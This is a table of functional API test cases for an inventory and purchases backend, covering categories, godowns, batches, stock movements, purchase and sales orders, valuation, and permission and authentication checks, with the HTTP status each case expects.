| TC-INV-053 | Inventory | Create duplicate category name | Category Building Materials already exists | POST /api/inventory/categories with same name | 409 Conflict with error message |
| TC-INV-054 | Inventory | Get all categories | Multiple categories exist | GET /api/inventory/categories | 200 OK with array of all categories |
| TC-INV-055 | Inventory | Get category by ID | Category with id CAT-001 exists | GET /api/inventory/categories/CAT-001 | 200 OK with category object |
| TC-INV-056 | Inventory | Get non-existent category | No category with id CAT-invalid exists | GET /api/inventory/categories/CAT-invalid | 404 Not Found |
| TC-INV-057 | Inventory | Update category | Category CAT-001 exists | PATCH /api/inventory/categories/CAT-001 with body: { "name": "Construction Materials" } | 200 OK with updated fields |
| TC-INV-058 | Inventory | Delete unused category | Category CAT-001 exists with no linked products | DELETE /api/inventory/categories/CAT-001 | 200 OK or 204 No Content |
| TC-INV-059 | Inventory | Delete category linked to products | Category CAT-001 exists with linked products | DELETE /api/inventory/categories/CAT-001 | 409 Conflict with error |
| TC-INV-060 | Inventory | Create godown (warehouse) | User logged in with inventory.manage permission | POST /api/inventory/godowns with body: { "name": "Warehouse A", "location": "Kathmandu", "capacity": 10000 } | 201 Created with id |
| TC-INV-061 | Inventory | Create duplicate godown name | Godown Warehouse A already exists | POST /api/inventory/godowns with name Warehouse A again | 409 Conflict with error |
| TC-INV-062 | Inventory | Get all godowns | Multiple godowns exist | GET /api/inventory/godowns | 200 OK with array of all godowns |
| TC-INV-063 | Inventory | Get godown by ID | Godown GDW-001 exists | GET /api/inventory/godowns/GDW-001 | 200 OK with godown object |
| TC-INV-064 | Inventory | Get non-existent godown | No godown GDW-invalid exists | GET /api/inventory/godowns/GDW-invalid | 404 Not Found |
| TC-INV-065 | Inventory | Update godown | Godown GDW-001 exists | PATCH /api/inventory/godowns/GDW-001 with body: { "name": "Updated Warehouse", "capacity": 15000 } | 200 OK with updated fields |
| TC-INV-066 | Inventory | Delete godown with no stock | Godown GDW-001 exists and is empty | DELETE /api/inventory/godowns/GDW-001 | 200 OK or 204 No Content |
| TC-INV-067 | Inventory | Delete godown with stock | Godown GDW-001 has product stock assigned | DELETE /api/inventory/godowns/GDW-001 | 409 Conflict with error |
| TC-INV-068 | Inventory | Delete godown without permission | User without inventory.manage | DELETE /api/inventory/godowns/GDW-001 | 403 Forbidden |
| TC-INV-069 | Inventory | Create product batch | Product PRD-abc123 exists | POST /api/inventory/batches with body: { "productId": "PRD-abc123", "batchNo": "BATCH-001", "expiryDate": "2026-12-31", "quantity": 100, "costPrice": 320.00 } | 201 Created with batch id |
| TC-INV-070 | Inventory | Create batch for non-existent product | No product PRD-invalid exists | POST /api/inventory/batches with productId=PRD-invalid | 404 Not Found |
| TC-INV-071 | Inventory | Get batches by product ID | Product PRD-abc123 has 3 batches | GET /api/inventory/batches?productId=PRD-abc123 | 200 OK with 3 batches |
| TC-INV-072 | Inventory | Get batch by ID | Batch BTCH-001 exists | GET /api/inventory/batches/BTCH-001 | 200 OK with batch object |
| TC-INV-073 | Inventory | Update batch quantity | Batch BTCH-001 exists with quantity 100 | PATCH /api/inventory/batches/BTCH-001 with body: { "quantity": 150 } | 200 OK with quantity=150 |
| TC-INV-074 | Inventory | Delete batch | Batch BTCH-001 exists with no linked movements | DELETE /api/inventory/batches/BTCH-001 | 200 OK or 204 No Content |
| TC-INV-075 | Inventory | Record stock movement (inward) | Product PRD-abc123 stock=500 | POST /api/inventory/movements with body: { "productId": "PRD-abc123", "type": "inward", "quantity": 100, "reference": "PO-001", "godownId": "GDW-001" } | 201 Created and stock becomes 600 |
| TC-INV-076 | Inventory | Record stock movement (outward) | Product PRD-abc123 stock=500 | POST /api/inventory/movements with body: { "productId": "PRD-abc123", "type": "outward", "quantity": 50, "reference": "SO-001", "godownId": "GDW-001" } | 201 Created and stock becomes 450 |
| TC-INV-077 | Inventory | Outward movement with insufficient stock | Product stock=10, request 100 outward | POST /api/inventory/movements with outward quantity=100 | 400 Bad Request with insufficient stock error |
| TC-INV-078 | Inventory | Get stock movements for a product | Product PRD-abc123 has 5 movements | GET /api/inventory/movements?productId=PRD-abc123 | 200 OK with 5 movement records |
| TC-INV-079 | Inventory | Get stock movements by type | 3 inward, 2 outward movements exist | GET /api/inventory/movements?type=outward | 200 OK with 2 outward |
| TC-INV-080 | Inventory | Get stock movements within date range | Movements in June 2026 | GET /api/inventory/movements?startDate=2026-06-01&endDate=2026-06-30 | 200 OK with movements between dates |
| TC-INV-081 | Inventory | Create stock group | User logged in with inventory.manage permission | POST /api/inventory/stock-groups with body: { "name": "Raw Materials", "description": "All raw material items" } | 201 Created with id |
| TC-INV-082 | Inventory | Create duplicate stock group name | Stock group Raw Materials exists | POST /api/inventory/stock-groups with same name | 409 Conflict with error |
| TC-INV-083 | Inventory | Get all stock groups | 5 stock groups exist | GET /api/inventory/stock-groups | 200 OK with 5 groups |
| TC-INV-084 | Inventory | Assign product to stock group | Group GRP-001 and product PRD-abc123 exist | POST /api/inventory/stock-groups/GRP-001/products with body: { "productId": "PRD-abc123" } | 200 OK with confirmation |
| TC-INV-085 | Inventory | Remove product from stock group | Product assigned to GRP-001 | DELETE /api/inventory/stock-groups/GRP-001/products/PRD-abc123 | 200 OK or 204 No Content |
| TC-INV-086 | Inventory | Get stock valuation for a product | Product costPrice=320.00, stock=500 | GET /api/inventory/valuation/PRD-abc123 | 200 OK with totalValue=160000.00 |
| TC-INV-087 | Inventory | Get stock valuation for all products | Multiple products exist | GET /api/inventory/valuation | 200 OK with array of valuations |
| TC-INV-088 | Inventory | Average cost calculation on inward movement | Product costPrice=320, stock=500; inward 100 at 340 | POST /api/inventory/movements with inward 100 units at unitCost=340; then GET /api/inventory/PRD-abc123 | costPrice becomes 323.33 |
| TC-INV-089 | Inventory | Create purchase order | User logged in with inventory.manage permission | POST /api/inventory/purchase-orders with supplierId, items | 201 Created with id and status=draft |
| TC-INV-090 | Inventory | Create purchase order with empty items | User logged in with inventory.manage permission | POST /api/inventory/purchase-orders with items=[] | 400 Bad Request with error |
| TC-INV-091 | Inventory | Get all purchase orders | 10 purchase orders exist | GET /api/inventory/purchase-orders | 200 OK with paginated list |
| TC-INV-092 | Inventory | Get purchase order by ID | PO PO-001 exists | GET /api/inventory/purchase-orders/PO-001 | 200 OK with full PO including items |
| TC-INV-093 | Inventory | Update purchase order status to ordered | PO PO-001 exists with status draft | PATCH /api/inventory/purchase-orders/PO-001 with body: { "status": "ordered" } | 200 OK with status=ordered |
| TC-INV-094 | Inventory | Receive purchase order | PO PO-001 exists with status ordered | PATCH /api/inventory/purchase-orders/PO-001 with body: { "status": "received" } | 200 OK with status=received and stock increased |
| TC-INV-095 | Inventory | Cancel purchase order | PO PO-001 exists with status draft | PATCH /api/inventory/purchase-orders/PO-001 with body: { "status": "cancelled" } | 200 OK with status=cancelled |
| TC-INV-096 | Inventory | Delete draft purchase order | PO PO-001 exists with status draft | DELETE /api/inventory/purchase-orders/PO-001 | 200 OK or 204 No Content |
| TC-INV-097 | Inventory | Delete received purchase order | PO PO-001 exists with status received | DELETE /api/inventory/purchase-orders/PO-001 | 409 Conflict with error |
| TC-INV-098 | Inventory | Create sales order | User logged in with inventory.manage permission | POST /api/inventory/sales-orders with customerId, items | 201 Created with id and status=draft |
| TC-INV-099 | Inventory | Create sales order with insufficient stock | Product stock=5, order qty=10 | POST /api/inventory/sales-orders with qty exceeding stock | 400 Bad Request with insufficient stock error |
| TC-INV-100 | Inventory | Convert sales order to invoice | SO SO-001 exists with status confirmed | POST /api/inventory/sales-orders/SO-001/convert | 201 Created with invoice, stock reduced |
| TC-INV-101 | Inventory | Transfer stock between godowns | GDW-001 has 100 units, GDW-002 exists | POST /api/inventory/stock-transfers with { "productId": "PRD-abc123", "quantity": 30, "fromGodownId": "GDW-001", "toGodownId": "GDW-002" } | 201 Created, source=70, dest increased by 30 |
| TC-INV-102 | Inventory | Transfer stock exceeding source godown stock | GDW-001 has 10 units | POST /api/inventory/stock-transfers with quantity=50 from GDW-001 | 400 Bad Request with insufficient stock error |
| TC-INV-103 | Inventory | Transfer to non-existent godown | GDW-001 exists, GDW-invalid does not | POST /api/inventory/stock-transfers to GDW-invalid | 404 Not Found |
| TC-INV-104 | Inventory | Transfer from non-existent godown | GDW-invalid does not exist | POST /api/inventory/stock-transfers from GDW-invalid | 404 Not Found |
| TC-INV-105 | Inventory | Get all stock transfers | 5 transfers exist | GET /api/inventory/stock-transfers | 200 OK with 5 transfers |
| TC-INV-106 | Inventory | Get transfers by godown | 3 from GDW-001, 2 from GDW-002 | GET /api/inventory/stock-transfers?fromGodownId=GDW-001 | 200 OK with 3 |
| TC-INV-107 | Inventory | Get stock transfer by ID | Transfer TRF-001 exists | GET /api/inventory/stock-transfers/TRF-001 | 200 OK with full transfer |
| TC-INV-108 | Inventory | Create product without SKU (auto-generate) | User logged in with inventory.manage permission | POST /api/inventory without SKU | 201 Created with auto-generated SKU |
| TC-INV-109 | Inventory | Update product to set active=false | Product PRD-abc123 exists with active=true | PATCH /api/inventory/PRD-abc123 with body: { "active": false } | 200 OK with active=false |
| TC-INV-110 | Inventory | Get only active products | Active and inactive products exist | GET /api/inventory?active=true&limit=100 | 200 OK with only active products |
| TC-INV-111 | Inventory | Create product with reorderLevel higher than stock | User logged in with inventory.manage permission | POST /api/inventory with stock=5, reorderLevel=50 | 201 Created with status=LowStock |
| TC-INV-112 | Inventory | Get inventory summary/dashboard stats | Products with various stock statuses | GET /api/inventory/summary | 200 OK with totalProducts, totalStock, lowStockCount, outOfStockCount, totalValue |
| TC-INV-113 | Inventory | Export inventory to CSV | Multiple products exist | GET /api/inventory/export?format=csv | 200 OK with Content-Type text/csv |
| TC-INV-114 | Inventory | Import inventory from CSV | User logged in with inventory.manage permission | POST /api/inventory/import with multipart CSV file | 200 OK with imported count and errors array |
| TC-INV-115 | Inventory | Import CSV with invalid data (negative price) | CSV has row with negative price | POST /api/inventory/import with invalid CSV | 200 OK with imported count and errors describing issue |
| TC-INV-116 | Inventory | Get low stock products | Products with stock <= reorderLevel exist | GET /api/inventory?status=LowStock | 200 OK with LowStock products |
| TC-INV-117 | Inventory | Get out of stock products | Products with stock <= 0 exist | GET /api/inventory?status=OutOfStock | 200 OK with products having stock<=0 |
| TC-INV-118 | Inventory | Update product costPrice | Product PRD-abc123 exists with costPrice=320.00 | PATCH /api/inventory/PRD-abc123 with body: { "costPrice": 350.00 } | 200 OK with costPrice=350.00 |
| TC-INV-119 | Inventory | Get product with image field | Product has productImage URL set | GET /api/inventory/PRD-abc123 | 200 OK with productImage field |
| TC-INV-120 | Inventory | Update product image | Product PRD-abc123 exists with productImage=null | PATCH /api/inventory/PRD-abc123 with body: { "productImage": "https://cdn.example.com/img.jpg" } | 200 OK with productImage set |
| TC-INV-121 | Inventory | Create product with maxStock validation | User logged in with inventory.manage permission | POST /api/inventory with maxStock=200 | 201 Created with maxStock=200 |
| TC-INV-122 | Inventory | Create product with brand field | User logged in with inventory.manage permission | POST /api/inventory with brand=Samsung | 201 Created with brand set |
| TC-INV-123 | Inventory | Filter products by brand | Samsung and LG products exist | GET /api/inventory?brand=Samsung | 200 OK with only Samsung products |
| TC-INV-124 | Inventory | Get products with multiple filters | Various products exist | GET /api/inventory?category=Electronics&status=InStock&active=true | 200 OK with matching products |
| TC-INV-125 | Inventory | Paginate with page exceeding total | 100 products exist | GET /api/inventory?page=100&limit=20 | 200 OK with empty data, total=100 |
| TC-INV-126 | Inventory | Batch update product prices | User logged in with inventory.manage permission | POST /api/inventory/batch-update with productIds and price update | 200 OK with confirmation |
| TC-INV-127 | Inventory | Create product with invalid unit value | User logged in with inventory.manage permission | POST /api/inventory with unit=gallons | 400 Bad Request - unit must be pcs, kg, or liter |
| TC-INV-128 | Inventory | Get movements paginated | 50 movements exist | GET /api/inventory/movements?page=1&limit=10 | 200 OK with 10 movements, total=50 |
| TC-INV-129 | Inventory | Get product with taxRate field | Product exists with price=380, taxRate=13 | GET /api/inventory/PRD-abc123 | 200 OK with taxRate=13 |
| TC-INV-130 | Inventory | Create godown without name | User logged in with inventory.manage permission | POST /api/inventory/godowns without name field | 400 Bad Request |
| TC-INV-131 | Inventory | Get godown with stock summary | GDW-001 has multiple products | GET /api/inventory/godowns/GDW-001/summary | 200 OK with stockCount, capacityUsed |
| TC-INV-132 | Inventory | Update category without permission | User without inventory.manage | PATCH /api/inventory/categories/CAT-001 | 403 Forbidden |
| TC-INV-133 | Inventory | Create stock group without name | User logged in with inventory.manage permission | POST /api/inventory/stock-groups without name | 400 Bad Request |
| TC-INV-134 | Inventory | Update stock group | Group GRP-001 exists | PATCH /api/inventory/stock-groups/GRP-001 with body: { "name": "Updated Name" } | 200 OK with updated name |
| TC-INV-135 | Inventory | Delete stock group (empty) | Group GRP-001 exists, no products | DELETE /api/inventory/stock-groups/GRP-001 | 200 OK or 204 |
| TC-INV-136 | Inventory | Delete stock group with linked products | Group GRP-001 has products | DELETE /api/inventory/stock-groups/GRP-001 | 409 Conflict |
| TC-INV-137 | Inventory | Get valuation with date filter | Valuation data across months | GET /api/inventory/valuation?date=2026-06-27 | 200 OK with snapshot as of date |
| TC-INV-138 | Inventory | Record movement without productId | User logged in with inventory.manage permission | POST /api/inventory/movements without productId | 400 Bad Request |
| TC-INV-139 | Inventory | Record movement without type | User logged in with inventory.manage permission | POST /api/inventory/movements without type | 400 Bad Request |
| TC-INV-140 | Inventory | Record movement with zero quantity | User logged in with inventory.manage permission | POST /api/inventory/movements with quantity=0 | 400 Bad Request |
| TC-INV-141 | Inventory | Record movement with negative quantity | User logged in with inventory.manage permission | POST /api/inventory/movements with quantity=-10 | 400 Bad Request |
| TC-INV-142 | Inventory | Get batch movements | Batch BTCH-001 has 3 movements | GET /api/inventory/batches/BTCH-001/movements | 200 OK with 3 movements |
| TC-INV-143 | Inventory | Create purchase order without supplier | User logged in with inventory.manage permission | POST /api/inventory/purchase-orders without supplierId | 400 Bad Request |
| TC-INV-144 | Inventory | Create PO with non-existent supplier | Supplier PTY-invalid does not exist | POST /api/inventory/purchase-orders with supplierId=PTY-invalid | 404 Not Found |
| TC-INV-145 | Inventory | Get purchase orders filtered by status | 5 draft, 3 ordered, 2 received POs | GET /api/inventory/purchase-orders?status=ordered | 200 OK with 3 |
| TC-INV-146 | Inventory | Get POs filtered by supplier | 7 from PTY-1, 3 from PTY-2 | GET /api/inventory/purchase-orders?supplierId=PTY-supplier1 | 200 OK with 7 |
| TC-INV-147 | Inventory | Get POs within date range | Orders in May and June 2026 | GET /api/inventory/purchase-orders?startDate=2026-06-01&endDate=2026-06-30 | 200 OK with June POs |
| TC-INV-148 | Inventory | Update PO items (draft) | PO-001 exists with status draft | PATCH /api/inventory/purchase-orders/PO-001 with updated items | 200 OK with updated items |
| TC-INV-149 | Inventory | Update PO items after ordered | PO-001 exists with status ordered | PATCH /api/inventory/purchase-orders/PO-001 with updated items | 400 Bad Request |
| TC-INV-150 | Inventory | Create sales order without customer | User logged in with inventory.manage permission | POST /api/inventory/sales-orders without customerId | 400 Bad Request |
| TC-INV-151 | Inventory | Get sales orders by customer | Customer PTY-customer1 has 8 orders | GET /api/inventory/sales-orders?customerId=PTY-customer1 | 200 OK with 8 |
| TC-INV-152 | Inventory | Get sales orders by status | 4 draft, 3 confirmed, 2 invoiced | GET /api/inventory/sales-orders?status=confirmed | 200 OK with 3 |
| TC-INV-153 | Inventory | Cancel sales order | SO-001 exists with status draft | PATCH /api/inventory/sales-orders/SO-001 with body: { "status": "cancelled" } | 200 OK with status=cancelled |
| TC-INV-154 | Inventory | Confirm sales order | SO-001 exists with status draft | PATCH /api/inventory/sales-orders/SO-001 with body: { "status": "confirmed" } | 200 OK with status=confirmed |
| TC-INV-155 | Inventory | Confirm sales order with insufficient stock | SO-001 has 10 units, stock=5 | PATCH /api/inventory/sales-orders/SO-001 with status=confirmed | 400 Bad Request with insufficient stock |
| TC-INV-156 | Inventory | Delete draft sales order | SO-001 exists with status draft | DELETE /api/inventory/sales-orders/SO-001 | 200 OK or 204 |
| TC-INV-157 | Inventory | Delete confirmed sales order | SO-001 exists with status confirmed | DELETE /api/inventory/sales-orders/SO-001 | 409 Conflict |
| TC-INV-158 | Inventory | Get stock transfer by reference | Transfer exists with reference PO-001 | GET /api/inventory/stock-transfers?reference=PO-001 | 200 OK with matching transfer |
| TC-INV-159 | Inventory | Get product stock across all godowns | Product in GDW-001 and GDW-002 | GET /api/inventory/PRD-abc123/godown-stock | 200 OK with stock per godown |
| TC-INV-160 | Inventory | Create product with very long name | User logged in with inventory.manage | POST /api/inventory with name > 255 chars | 400 Bad Request |
| TC-INV-161 | Inventory | Create product with special characters in name | User logged in with inventory.manage | POST /api/inventory with name containing special chars like #, (), - | 201 Created with name stored as provided |
| TC-INV-162 | Inventory | Update product to set supplier | Product PRD-abc123 exists with supplier=null | PATCH /api/inventory/PRD-abc123 with body: { "supplier": "PTY-supplier1" } | 200 OK |
| TC-INV-163 | Inventory | Update product to set location | Product PRD-abc123 exists with location=null | PATCH /api/inventory/PRD-abc123 with body: { "location": "Shelf A-12, Warehouse B" } | 200 OK |
| TC-INV-164 | Inventory | Get movements for non-existent product | Product PRD-invalid does not exist | GET /api/inventory/movements?productId=PRD-invalid | 200 OK with empty array |
| TC-INV-165 | Inventory | Update batch without permission | User without inventory.manage | PATCH /api/inventory/batches/BTCH-001 | 403 Forbidden |
| TC-INV-166 | Inventory | Create batch with past expiry date | Product PRD-abc123 exists | POST /api/inventory/batches with expiryDate=2020-01-01 | 400 Bad Request if future dates enforced |
| TC-INV-167 | Inventory | Get valuation for non-existent product | No product PRD-invalid exists | GET /api/inventory/valuation/PRD-invalid | 404 Not Found |
| TC-INV-168 | Inventory | Create PO with qty exceeding maxStock | Product maxStock=200, order qty=500 | POST /api/inventory/purchase-orders with qty=500 | 400 Bad Request with warning |
| TC-INV-169 | Inventory | Get products with zero stock | Products with stock=0 and >0 exist | GET /api/inventory?stock=0 | 200 OK with products having stock=0 |
| TC-INV-170 | Inventory | Update product reorderLevel to negative | Product PRD-abc123 exists | PATCH /api/inventory/PRD-abc123 with body: { "reorderLevel": -5 } | 400 Bad Request |
| TC-INV-171 | Inventory | Batch delete products (all free) | 3 products with no linked transactions | POST /api/inventory/batch-delete with 3 productIds | 200 OK with confirmation of 3 deleted |
| TC-INV-172 | Inventory | Batch delete with mixed states | 2 free, 1 linked to PO | POST /api/inventory/batch-delete with mixed products | 207 Multi-Status with deleted and errors |
| TC-INV-173 | Inventory | Sort products by created date ascending | Products created at different times | GET /api/inventory?sort=createdAt&order=asc | 200 OK with oldest first |
| TC-INV-174 | Inventory | Sort products by name descending | Multiple products exist | GET /api/inventory?sort=name&order=desc | 200 OK with reverse alphabetical |
| TC-INV-175 | Inventory | Create product with costPrice > price | User logged in with inventory.manage | POST /api/inventory with price=100, costPrice=150 | 201 Created (system allows it) |
| TC-INV-176 | Inventory | Transfer stock from godown to itself | GDW-001 exists | POST /api/inventory/stock-transfers from GDW-001 to GDW-001 | 400 Bad Request - must differ |
| TC-INV-177 | Inventory | Get batch by batch number | Batch exists with batchNo BATCH-001 | GET /api/inventory/batches?batchNo=BATCH-001 | 200 OK with matching batch |
| TC-INV-178 | Inventory | Update PO expected date | PO-001 exists with status ordered | PATCH /api/inventory/purchase-orders/PO-001 with body: { "expectedDate": "2026-08-01" } | 200 OK |
| TC-INV-179 | Inventory | Create product with notes field | User logged in with inventory.manage | POST /api/inventory with notes=Handle with care | 201 Created with notes stored |
| TC-INV-180 | Inventory | Get recently created products | Products created at various times | GET /api/inventory?sort=createdAt&order=desc&limit=5 | 200 OK with 5 most recent |
| TC-INV-181 | Inventory | Verify status=InStock when stock > reorderLevel | Product stock=500, reorderLevel=50 | GET /api/inventory/PRD-abc123 | 200 OK with status=InStock |
| TC-INV-182 | Inventory | Verify status=LowStock at boundary (stock == reorderLevel) | Product stock=50, reorderLevel=50 | PATCH /api/inventory/PRD-abc123 with stock=50, reorderLevel=50; GET product | 200 OK with status=LowStock |
| TC-INV-183 | Inventory | Verify status=InStock at boundary (stock == reorderLevel+1) | Product stock=51, reorderLevel=50 | PATCH /api/inventory/PRD-abc123 with stock=51; GET product | 200 OK with status=InStock |
| TC-INV-184 | Inventory | Verify status=OutOfStock at stock=0 | Product has stock=0 | PATCH /api/inventory/PRD-abc123 with stock=0; GET product | 200 OK with status=OutOfStock |
| TC-INV-185 | Inventory | Get product with all optional fields as null | Product exists with only required fields | POST /api/inventory with minimal fields; GET that product | 200 OK with optional fields=null |
| TC-INV-186 | Inventory | Create product with maxStock equal to stock | User logged in with inventory.manage | POST /api/inventory with stock=100, maxStock=100 | 201 Created |
| TC-INV-187 | Inventory | Access inventory endpoint without auth | No auth token | GET /api/inventory | 401 Unauthorized |
| TC-INV-188 | Inventory | Access inventory with expired token | Expired JWT | GET /api/inventory with Bearer expiredToken | 401 Unauthorized |
| TC-INV-189 | Inventory | Get LowStock and OutOfStock counts via summary | 3 LowStock, 2 OutOfStock | GET /api/inventory/summary | 200 OK with lowStockCount=3, outOfStockCount=2 |
| TC-INV-190 | Inventory | Get valuation total across all products | 5 products with total value 500000 | GET /api/inventory/valuation | 200 OK with grandTotal=500000.00 |
| TC-INV-191 | Inventory | Create product variant (different SKU) | Product T-Shirt Red exists | POST /api/inventory with name=T-Shirt Blue, different SKU/barcode | 201 Created with distinct id |
| TC-INV-192 | Inventory | Delete category without permission | User without inventory.manage | DELETE /api/inventory/categories/CAT-001 | 403 Forbidden |
| TC-INV-193 | Inventory | Update category name to empty string | Category CAT-001 exists | PATCH /api/inventory/categories/CAT-001 with body: { "name": "" } | 400 Bad Request |
| TC-INV-194 | Inventory | Outward movement exceeding stock | Product has stock=10 | POST /api/inventory/movements with outward quantity=20 | 400 Bad Request |
| TC-INV-195 | Inventory | Get stock transfer with invalid ID | No valid ID pattern | GET /api/inventory/stock-transfers/INVALID | 400 Bad Request |
| TC-INV-196 | Inventory | Create PO with rate zero | User logged in with inventory.manage | POST /api/inventory/purchase-orders with rate=0 | 400 Bad Request |
| TC-INV-197 | Inventory | Create SO with rate zero | User logged in with inventory.manage | POST /api/inventory/sales-orders with rate=0 | 400 Bad Request |
| TC-INV-198 | Inventory | Create SO with quantity zero | User logged in with inventory.manage | POST /api/inventory/sales-orders with quantity=0 | 400 Bad Request |
| TC-INV-199 | Inventory | Get categories with pagination | 25 categories exist | GET /api/inventory/categories?page=1&limit=10 | 200 OK with 10, total=25 |
| TC-INV-200 | Inventory | Verify barcode uniqueness on update | Product A has barcode X, B has Y | PATCH /api/inventory/PRD-B with body: { "barcode": "X" } | 409 Conflict with error |
| TC-PUR-001 | Purchases | Create a purchase with all required fields | User logged in with purchases.manage permission | POST /api/purchases with invoiceNo, supplierId, items, subtotal, tax, grandTotal, status=completed | 201 Created with id matching PUR-{hex} |
| TC-PUR-002 | Purchases | Create purchase without invoiceNo | User logged in with purchases.manage permission | POST /api/purchases without invoiceNo | 400 Bad Request with error |
| TC-PUR-003 | Purchases | Create purchase with duplicate invoiceNo | Existing purchase has invoiceNo PUR-001 | POST /api/purchases with same invoiceNo | 409 Conflict |
| TC-PUR-004 | Purchases | Create purchase without supplierId | User logged in with purchases.manage | POST /api/purchases without supplierId | 400 Bad Request |
| TC-PUR-005 | Purchases | Create purchase with non-existent supplier | Supplier PTY-invalid does not exist | POST /api/purchases with supplierId=PTY-invalid | 404 Not Found |
| TC-PUR-006 | Purchases | Create purchase without items array | User logged in with purchases.manage | POST /api/purchases without items | 400 Bad Request |
| TC-PUR-007 | Purchases | Create purchase with empty items array | User logged in with purchases.manage | POST /api/purchases with items=[] | 400 Bad Request |
| TC-PUR-008 | Purchases | Create purchase with non-existent product | Product PRD-invalid does not exist | POST /api/purchases with productId=PRD-invalid | 404 Not Found |
| TC-PUR-009 | Purchases | Create purchase with multiple items | 2 products exist | POST /api/purchases with 2 items | 201 Created with 2 items in response |
| TC-PUR-010 | Purchases | Create purchase without purchases.manage permission | User without purchases.manage | POST /api/purchases | 403 Forbidden |
| TC-PUR-011 | Purchases | Get all purchases with default pagination | 25+ purchases exist | GET /api/purchases | 200 OK with paginated list |
| TC-PUR-012 | Purchases | Get all purchases with custom pagination | 100 purchases exist | GET /api/purchases?page=3&limit=10 | 200 OK with 10, page=3 |
| TC-PUR-013 | Purchases | Get purchase by ID | Purchase PUR-abc123 exists | GET /api/purchases/PUR-abc123 | 200 OK with full purchase object |
| TC-PUR-014 | Purchases | Get purchase by non-existent ID | No purchase PUR-invalid exists | GET /api/purchases/PUR-invalid | 404 Not Found |
| TC-PUR-015 | Purchases | Update purchase status to completed | Purchase PUR-abc123 exists with status draft | PATCH /api/purchases/PUR-abc123 with body: { "status": "completed" } | 200 OK with status=completed and stock increased |
| TC-PUR-016 | Purchases | Update purchase items (draft) | Purchase PUR-abc123 exists with status draft | PATCH /api/purchases/PUR-abc123 with updated items | 200 OK |
| TC-PUR-017 | Purchases | Update purchase after completion | Purchase PUR-abc123 exists with status completed | PATCH /api/purchases/PUR-abc123 with item changes | 400 Bad Request |
| TC-PUR-018 | Purchases | Update non-existent purchase | No purchase PUR-invalid exists | PATCH /api/purchases/PUR-invalid | 404 Not Found |
| TC-PUR-019 | Purchases | Update purchase without permission | User without purchases.manage | PATCH /api/purchases/PUR-abc123 | 403 Forbidden |
| TC-PUR-020 | Purchases | Delete draft purchase | Purchase PUR-abc123 exists with status draft | DELETE /api/purchases/PUR-abc123 | 200 OK or 204 |
| TC-PUR-021 | Purchases | Delete completed purchase | Purchase PUR-abc123 exists with status completed | DELETE /api/purchases/PUR-abc123 | 409 Conflict |
| TC-PUR-022 | Purchases | Delete non-existent purchase | No purchase PUR-invalid exists | DELETE /api/purchases/PUR-invalid | 404 Not Found |
| TC-PUR-023 | Purchases | Delete purchase without permission | User without purchases.manage | DELETE /api/purchases/PUR-abc123 | 403 Forbidden |
| TC-PUR-024 | Purchases | Search purchases by invoice number | Purchase with invoiceNo PUR-2026-001 exists | GET /api/purchases?search=PUR-2026-001 | 200 OK with matching purchase |
| TC-PUR-025 | Purchases | Search purchases by supplier name | Supplier Ram Traders has purchases | GET /api/purchases?search=Ram+Traders | 200 OK with matching purchases |
| TC-PUR-026 | Purchases | Filter purchases by supplier | Supplier PTY-supplier1 has 8 purchases | GET /api/purchases?supplierId=PTY-supplier1 | 200 OK with 8 |
| TC-PUR-027 | Purchases | Filter purchases by status | Completed purchases exist | GET /api/purchases?status=completed | 200 OK with only completed |
| TC-PUR-028 | Purchases | Filter purchases by date range | Purchases in June 2026 | GET /api/purchases?startDate=2026-06-01&endDate=2026-06-30 | 200 OK with June purchases |
| TC-PUR-029 | Purchases | Sort purchases by date descending | Purchases on different dates | GET /api/purchases?sort=date&order=desc | 200 OK with most recent first |
| TC-PUR-030 | Purchases | Sort purchases by grandTotal ascending | Purchases with varying totals | GET /api/purchases?sort=grandTotal&order=asc | 200 OK with smallest first |
| TC-PUR-031 | Purchases | Create completed purchase and verify stock increase | Product stock=500 | POST /api/purchases as completed with 100 units; GET /api/inventory/product | 201 Created then 200 OK with stock=600 |
| TC-PUR-032 | Purchases | Draft purchase does not increase stock | Product stock=500 | POST /api/purchases as draft with 100 units; GET /api/inventory/product | 201 Created then stock still 500 |
| TC-PUR-033 | Purchases | Cancel completed purchase restores stock | Purchase added 100 units to stock (500 to 600) | PATCH /api/purchases/PUR-xxx with status=cancelled; GET product inventory | 200 OK then stock=500 |
| TC-PUR-034 | Purchases | Create purchase with discount | User logged in with purchases.manage | POST /api/purchases with discount=1000 | 201 Created with discount applied |
| TC-PUR-035 | Purchases | Create purchase with discount exceeding subtotal | User logged in with purchases.manage | POST /api/purchases with discount > subtotal | 400 Bad Request |
| TC-PUR-036 | Purchases | Create purchase with negative discount | User logged in with purchases.manage | POST /api/purchases with discount=-100 | 400 Bad Request |
| TC-PUR-037 | Purchases | Create purchase with negative tax | User logged in with purchases.manage | POST /api/purchases with tax=-50 | 400 Bad Request |
| TC-PUR-038 | Purchases | Create purchase with negative grandTotal | User logged in with purchases.manage | POST /api/purchases resulting in negative grandTotal | 400 Bad Request |
| TC-PUR-039 | Purchases | Get purchases by supplier with date range | Supplier has purchases in June and July | GET /api/purchases?supplierId=PTY-1&startDate=2026-06-01&endDate=2026-06-30 | 200 OK with only June purchases |
| TC-PUR-040 | Purchases | Get purchase summary/aggregate | Multiple purchases exist | GET /api/purchases/summary | 200 OK with totalPurchases, totalAmount, averageAmount |
| TC-PUR-041 | Purchases | Export purchases to CSV | Purchases exist | GET /api/purchases/export?format=csv | 200 OK with Content-Type text/csv |
| TC-PUR-042 | Purchases | Create purchase with supplierName only | User logged in with purchases.manage | POST /api/purchases with supplierName instead of supplierId | 201 Created or 400 depending on config |
| TC-PUR-043 | Purchases | SupplierId and supplierName mismatch resolved | Supplier id PTY-1 has name Ram Traders | POST /api/purchases with correct supplierId but wrong supplierName | 201 Created with actual supplierName from DB |
| TC-PUR-044 | Purchases | Get purchase with item details | Purchase has 3 items | GET /api/purchases/PUR-abc123 | 200 OK with items array each having productId, quantity, rate, amount |
| TC-PUR-045 | Purchases | Update status from draft to cancelled | Purchase exists with status draft | PATCH /api/purchases/PUR-abc123 with body: { "status": "cancelled" } | 200 OK |
| TC-PUR-046 | Purchases | Update status from completed to cancelled | Purchase exists with status completed | PATCH /api/purchases/PUR-abc123 with status=cancelled; GET product inventory | 200 OK then stock restored |
| TC-PUR-047 | Purchases | Restore cancelled purchase to completed | Purchase exists with status cancelled | PATCH /api/purchases/PUR-abc123 with status=completed; GET product inventory | 200 OK then stock increased |
| TC-PUR-048 | Purchases | Search purchases with no results | No match for ZZZZ | GET /api/purchases?search=ZZZZNONEXISTENT | 200 OK with empty array |
